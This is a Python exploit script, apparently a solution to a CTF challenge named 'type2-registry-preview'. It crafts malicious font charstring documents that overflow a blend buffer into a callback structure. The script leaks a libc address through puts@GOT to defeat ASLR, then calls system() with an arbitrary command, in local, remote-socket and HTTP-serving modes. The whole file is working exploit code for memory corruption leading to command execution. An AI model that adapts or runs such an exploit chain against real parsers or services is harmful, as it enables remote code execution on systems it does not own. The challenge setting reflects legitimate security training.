#!/usr/bin/env python3
import argparse
import os
import socket
import struct
import subprocess
import sys
import threading
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler
from pathlib import Path

# Fixed addresses in the non-PIE binary
PUTS_PLT = 0x401170
PUTS_GOT = 0x406010
MAIN     = 0x4034ac
BSS_STR  = 0x4061a8          # g_runtime.blendVector
MAGIC    = 0x43414c4c        # 'CALL'


def p16(x: int) -> bytes:
    return struct.pack('>H', x)


def p32(x: int) -> bytes:
    return struct.pack('>I', x & 0xffffffff)


def enc_num(n: int) -> bytes:
    """Encode a Type2/CFF-like integer used by the challenge."""
    n &= 0xffffffff
    if n & 0x80000000:
        sn = n - 0x100000000
    else:
        sn = n

    if -107 <= sn <= 107:
        return bytes([sn + 139])
    if 108 <= sn <= 1131:
        v = sn - 108
        return bytes([247 + v // 256, v % 256])
    if -1131 <= sn <= -108:
        v = -sn - 108
        return bytes([251 + v // 256, v % 256])
    if -32768 <= sn <= 32767:
        return b'\x1c' + struct.pack('>h', sn)
    return b'\x1d' + struct.pack('>i', sn)


def esc(op: int) -> bytes:
    return bytes([12, op])


def op_put(value: int, idx: int) -> bytes:
    # escaped operator 20: transient[idx] = value
    return enc_num(value) + enc_num(idx) + esc(20)


def callback_charstring(callback: int, arg0: int, prefix_bytes: bytes = b'') -> bytes:
    """
    Build one charstring that:
      1. fills transient[0..21]
      2. triggers escaped blend with count=22
      3. overflows blendVector[16] into execObject {tag, callback, arg0}
    prefix_bytes is written at BSS_STR via blendVector[0..15].
    """
    vals = [0] * 22

    if len(prefix_bytes) > 64:
        raise ValueError('prefix_bytes must be at most 64 bytes')
    for i in range(0, len(prefix_bytes), 4):
        vals[i // 4] = int.from_bytes(prefix_bytes[i:i+4].ljust(4, b'\0'), 'little')

    vals[16] = MAGIC
    vals[17] = 0
    vals[18] = callback & 0xffffffff
    vals[19] = (callback >> 32) & 0xffffffff
    vals[20] = arg0 & 0xffffffff
    vals[21] = (arg0 >> 32) & 0xffffffff

    cs = b''.join(op_put(v, i) for i, v in enumerate(vals))
    cs += enc_num(0) + enc_num(22) + esc(16)   # blend offset=0, count=22
    cs += b'\x0e'                              # endchar
    return cs


def build_doc(charstrings, text: bytes | None = None) -> bytes:
    if text is None:
        text = bytes(range(ord('A'), ord('A') + len(charstrings)))
    if len(text) == 0 or len(text) > 256:
        raise ValueError('bad text length')
    if len(charstrings) > 256:
        raise ValueError('too many glyphs')

    # Header: glyphWidth, glyphHeight, fallbackGlyph, encodingCount, textLen
    data = bytearray(struct.pack('>HHHHI', 1, 1, 0, len(charstrings), len(text)))

    # encoding table: charCode:uint8 + glyphIndex:uint16
    for i, ch in enumerate(text[:len(charstrings)]):
        data += bytes([ch]) + p16(i)

    # INDEX: count:uint16, offSize:uint8, offsets[count+1], object bytes
    offsets = [1]
    cur = 1
    for cs in charstrings:
        cur += len(cs)
        offsets.append(cur)

    off_size = 2 if cur <= 0xffff else 4
    data += p16(len(charstrings)) + bytes([off_size])
    for off in offsets:
        data += off.to_bytes(off_size, 'big')
    data += b''.join(charstrings)
    data += text
    return bytes(data)


def readelf_symbol(libc_path: str, name: str) -> int:
    out = subprocess.check_output(['readelf', '-sW', libc_path], text=True)
    best = None
    for line in out.splitlines():
        parts = line.split()
        if len(parts) < 8:
            continue
        sym = parts[-1].split('@')[0]
        if sym == name:
            val = int(parts[1], 16)
            if val:
                best = val
                break
    if best is None:
        raise RuntimeError(f'cannot find {name} in {libc_path}')
    return best


def make_stage1(out_path: str) -> bytes:
    # Glyph A leaks puts@GOT through puts@PLT.
    # Glyph B calls main(1, junk), causing recursive main() to read stage2 from stdin.
    stage1 = build_doc([
        callback_charstring(PUTS_PLT, PUTS_GOT),
        callback_charstring(MAIN, 1),
    ], b'AB')
    Path(out_path).write_bytes(stage1)
    return stage1


def make_stage2(system_addr: int, command: str, out_path: str | None = None) -> bytes:
    cmd = command.encode() + b'\0'
    stage2 = build_doc([callback_charstring(system_addr, BSS_STR, cmd)], b'A')
    if out_path:
        Path(out_path).write_bytes(stage2)
    return stage2


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    buf = bytearray()
    while marker not in buf:
        chunk = sock.recv(1)
        if not chunk:
            raise EOFError(f'EOF before marker {marker!r}; got {bytes(buf)!r}')
        buf += chunk
    return bytes(buf)


def recv_line(sock: socket.socket) -> bytes:
    buf = bytearray()
    while True:
        c = sock.recv(1)
        if not c:
            break
        if c == b'\n':
            break
        buf += c
    return bytes(buf)


def exploit_remote(args):
    make_stage1(args.stage1)
    puts_off = readelf_symbol(args.libc, 'puts')
    system_off = readelf_symbol(args.libc, 'system')

    s = socket.create_connection((args.host, args.port), timeout=15)
    banner = recv_until(s, b'Enter URL to download your font file:')
    sys.stdout.buffer.write(banner + b'\n')

    s.sendall(args.url.encode() + b'\n')

    marker = b'[+] charstrings: 2\n\n'
    pre = recv_until(s, marker)
    sys.stdout.buffer.write(pre)

    leak_line = recv_line(s)
    if len(leak_line) < 5:
        raise RuntimeError(f'puts leak too short: {leak_line!r}. Re-run; raw puts leak can rarely contain newline/null early.')

    leak = int.from_bytes(leak_line[:6].ljust(8, b'\0'), 'little')
    libc_base = leak - puts_off
    system_addr = libc_base + system_off

    print(f'[+] raw puts leak: {leak_line.hex()}')
    print(f'[+] puts      = {hex(leak)}')
    print(f'[+] libc base = {hex(libc_base)}')
    print(f'[+] system    = {hex(system_addr)}')

    stage2 = make_stage2(system_addr, args.cmd, args.stage2)
    s.sendall(stage2)
    s.shutdown(socket.SHUT_WR)

    rest = bytearray()
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        rest += chunk
    sys.stdout.buffer.write(rest)
    s.close()


def exploit_local(args):
    make_stage1(args.stage1)
    puts_off = readelf_symbol(args.libc, 'puts')
    system_off = readelf_symbol(args.libc, 'system')

    proc = subprocess.Popen(
        [args.binary, args.stage1],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        cwd=args.cwd,
    )

    marker = b'[+] charstrings: 2\n\n'
    buf = bytearray()
    while marker not in buf:
        c = proc.stdout.read(1)
        if not c:
            raise EOFError(bytes(buf))
        buf += c
    sys.stdout.buffer.write(buf)

    leak_line = bytearray()
    while True:
        c = proc.stdout.read(1)
        if c in (b'', b'\n'):
            break
        leak_line += c

    leak = int.from_bytes(bytes(leak_line[:6]).ljust(8, b'\0'), 'little')
    libc_base = leak - puts_off
    system_addr = libc_base + system_off

    print(f'[+] raw puts leak: {bytes(leak_line).hex()}')
    print(f'[+] puts      = {hex(leak)}')
    print(f'[+] libc base = {hex(libc_base)}')
    print(f'[+] system    = {hex(system_addr)}')

    stage2 = make_stage2(system_addr, args.cmd, args.stage2)
    proc.stdin.write(stage2)
    proc.stdin.close()
    sys.stdout.buffer.write(proc.stdout.read())
    proc.wait(timeout=5)


def serve(args):
    make_stage1(args.stage1)
    directory = str(Path(args.stage1).resolve().parent)

    class Handler(SimpleHTTPRequestHandler):
        def __init__(self, *h_args, **h_kwargs):
            super().__init__(*h_args, directory=directory, **h_kwargs)

    httpd = ThreadingHTTPServer((args.listen, args.http_port), Handler)
    print(f'[+] serving {args.stage1} on http://{args.listen}:{args.http_port}/{Path(args.stage1).name}')
    httpd.serve_forever()


def main():
    ap = argparse.ArgumentParser(description='Exploit for type2-registry-preview CTF challenge')
    sub = ap.add_subparsers(dest='mode', required=True)

    p = sub.add_parser('make', help='only generate stage1.mdoc')
    p.add_argument('--stage1', default='stage1.mdoc')

    p = sub.add_parser('serve', help='serve stage1.mdoc over HTTP')
    p.add_argument('--stage1', default='stage1.mdoc')
    p.add_argument('--listen', default='0.0.0.0')
    p.add_argument('--http-port', type=int, default=8000)

    p = sub.add_parser('local', help='run exploit against local binary directly')
    p.add_argument('binary')
    p.add_argument('--libc', default='/lib/x86_64-linux-gnu/libc.so.6')
    p.add_argument('--cmd', default='cat flag.txt')
    p.add_argument('--cwd', default='.')
    p.add_argument('--stage1', default='stage1.mdoc')
    p.add_argument('--stage2', default='stage2.mdoc')

    p = sub.add_parser('remote', help='run exploit against socat service')
    p.add_argument('host')
    p.add_argument('port', type=int)
    p.add_argument('--url', required=True, help='URL reachable by the challenge curl; should serve stage1.mdoc')
    p.add_argument('--libc', required=True, help='libc.so.6 from the challenge Docker image')
    p.add_argument('--cmd', default='cat flag.txt')
    p.add_argument('--stage1', default='stage1.mdoc')
    p.add_argument('--stage2', default='stage2.mdoc')

    args = ap.parse_args()
    if args.mode == 'make':
        make_stage1(args.stage1)
        print(f'[+] wrote {args.stage1}')
    elif args.mode == 'serve':
        serve(args)
    elif args.mode == 'local':
        exploit_local(args)
    elif args.mode == 'remote':
        exploit_remote(args)


if __name__ == '__main__':
    main()
